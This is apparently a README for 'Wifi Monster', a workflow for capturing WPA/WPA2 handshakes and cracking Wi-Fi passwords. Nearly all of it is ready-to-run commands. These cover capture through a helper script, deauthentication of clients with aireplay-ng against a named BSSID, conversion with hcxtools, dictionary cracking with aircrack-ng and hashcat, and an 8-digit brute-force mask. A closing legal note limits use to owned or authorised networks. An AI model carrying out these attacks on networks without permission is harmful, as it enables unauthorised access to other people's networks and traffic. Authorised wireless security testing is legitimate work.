# Wifi Monster

A simple workflow to export WPA/WPA2 handshakes and verify/crack them using familiar tools.

It includes a minimal helper script `export_handshake.sh` that scans, lets you pick a target, and saves a capture file for later analysis. The capture filename includes the ESSID and BSSID for easy tracking, plus a small `.info` sidecar with metadata.

## Requirements

- Linux with bash and sudo
- aircrack-ng suite (airmon-ng, airodump-ng, aireplay-ng)
- Optional tools:
	- hcxtools (hcxpcapngtool, hcxhashtool) for 22000 conversion and inspection
	- hashcat for cracking
	- wireshark-cli (tshark) for packet-level inspection

Install on Debian/Ubuntu:

```bash
sudo apt-get update
sudo apt-get install -y aircrack-ng hcxtools hashcat wireshark-cli
```

## Export a handshake (.cap)

Run the helper and follow prompts (requires root):

```bash
sudo ./export_handshake.sh
```

- Select your wireless interface (auto-detected) and a target network.
- The script captures for a short period and saves a file like:
	- `handshake_<ESSID>_<BSSID>-01.cap`
	- Example: `handshake_A30_46-EC-E1-75-FC-2B-01.cap`
- It also writes `handshake_<ESSID>_<BSSID>.info` with ESSID/BSSID/Channel/timestamp.

Tip: If deauth is blocked by your adapter/AP, the script still passively captures. Ensure at least one client is connected to the AP. You can increase capture time inside the script by changing `HANDSHAKE_WAIT_MINUTES`.

## Verify the handshake (no wordlist)

Quick check with aircrack-ng:

```bash
aircrack-ng -a2 -b 46:EC:E1:75:FC:2B handshake_A30_46-EC-E1-75-FC-2B-01.cap
```

Convert to 22000 and inspect with hcxtools:

```bash
hcxpcapngtool -o a30.22000 handshake_A30_46-EC-E1-75-FC-2B-01.cap
hcxhashtool -i a30.22000 --info
```

See EAPOL frames with tshark (optional):

```bash
tshark -r handshake_A30_46-EC-E1-75-FC-2B-01.cap -Y "eapol && wlan.bssid==46:EC:E1:75:FC:2B" | wc -l
```

## Crack with a dictionary (passwords.txt)

Using aircrack-ng directly on the capture:

```bash
aircrack-ng -w passwords.txt -b 46:EC:E1:75:FC:2B handshake_A30_46-EC-E1-75-FC-2B-01.cap
```

Using hashcat (faster, supports GPU):

```bash
# Convert capture to 22000 format
hcxpcapngtool -o a30.22000 handshake_A30_46-EC-E1-75-FC-2B-01.cap

# Run a wordlist attack
hashcat -m 22000 -a 0 a30.22000 passwords.txt

# Show cracked results when done
hashcat -m 22000 a30.22000 --show
```

Filter the hash file to a specific ESSID or BSSID (recommended if multiple networks are present):

```bash
hcxhashtool -i a30.22000 --filter-by-essid "A30" -o a30_only.22000
# or
hcxhashtool -i a30.22000 --filter-by-ap 46:EC:E1:75:FC:2B -o a30_only.22000
```

## Brute-force all 8-digit numbers

Mask attack for 00000000–99999999:

```bash
hashcat -m 22000 -a 3 a30.22000 ?d?d?d?d?d?d?d?d
```

Resume-able session:

```bash
hashcat -m 22000 -a 3 --session A30-8d a30.22000 ?d?d?d?d?d?d?d?d
hashcat --restore --session A30-8d
```

## Troubleshooting

- Deauth failed/not permitted:
	- Check injection: `aireplay-ng --test <mon_iface>`
	- Set regulatory domain (example): `sudo iw reg set US`
	- Try unicast deauth to a specific client:
		```bash
		sudo aireplay-ng --deauth 10 -a 46:EC:E1:75:FC:2B -c <CLIENT_MAC> wlo1mon
		```
- No handshake found:
	- Increase `HANDSHAKE_WAIT_MINUTES` in `export_handshake.sh`
	- Ensure at least one client is connected to the AP
	- Try at a different time when clients are active

## Legal

Capture and cracking must only be performed on networks you own or have explicit permission to test. Misuse may violate laws and terms of service.
